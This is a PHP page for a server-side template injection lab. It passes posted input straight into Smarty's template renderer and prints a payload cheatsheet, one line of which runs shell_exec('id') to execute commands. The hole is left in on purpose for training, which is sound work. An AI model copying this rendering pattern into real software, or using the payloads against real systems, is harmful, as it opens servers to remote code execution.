<?php
require_once __DIR__ . '/vendor/autoload.php';

$title = 'SSTI Lab — Smarty (PHP / Smarty)';
$probe = '{$smarty.version}';
$cheatsheet = <<<'EOT'
Probe:     {$smarty.version}  -> version string
Math:      {math equation="7*7"}  -> 49
Assign:    {assign var="x" value=7*7}{$x}  -> 49
Include:   {include file="string:`shell_exec('id')`"}
EOT;

foreach (['/tmp/smarty_c', '/tmp/smarty_cache', '/tmp/smarty_cfg'] as $d) {
    if (!is_dir($d)) {
        mkdir($d, 0777, true);
    }
}

$smarty = new Smarty();
$smarty->setCompileDir('/tmp/smarty_c');
$smarty->setCacheDir('/tmp/smarty_cache');
$smarty->setConfigDir('/tmp/smarty_cfg');

$payload = $probe;
$result  = null;
$error   = null;

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $payload = $_POST['payload'] ?? '';
    try {
        $result = $smarty->fetch('string:' . $payload);
    } catch (\Throwable $e) {
        $error = $e->getMessage();
    }
}
?>
<!DOCTYPE html>
<html><head><title><?= htmlspecialchars($title) ?></title></head><body>
<h1><?= htmlspecialchars($title) ?></h1>
<form method="POST">
  <textarea name="payload" rows="6" cols="80"><?= htmlspecialchars($payload) ?></textarea><br><br>
  <input type="submit" value="Render">
</form>
<?php if ($result !== null): ?>
<h2>Result</h2><pre><?= htmlspecialchars($result) ?></pre>
<?php elseif ($error !== null): ?>
<h2>Error</h2><pre><?= htmlspecialchars($error) ?></pre>
<?php endif; ?>
<hr><h2>Cheatsheet</h2><pre><?= htmlspecialchars($cheatsheet) ?></pre>
</body></html>
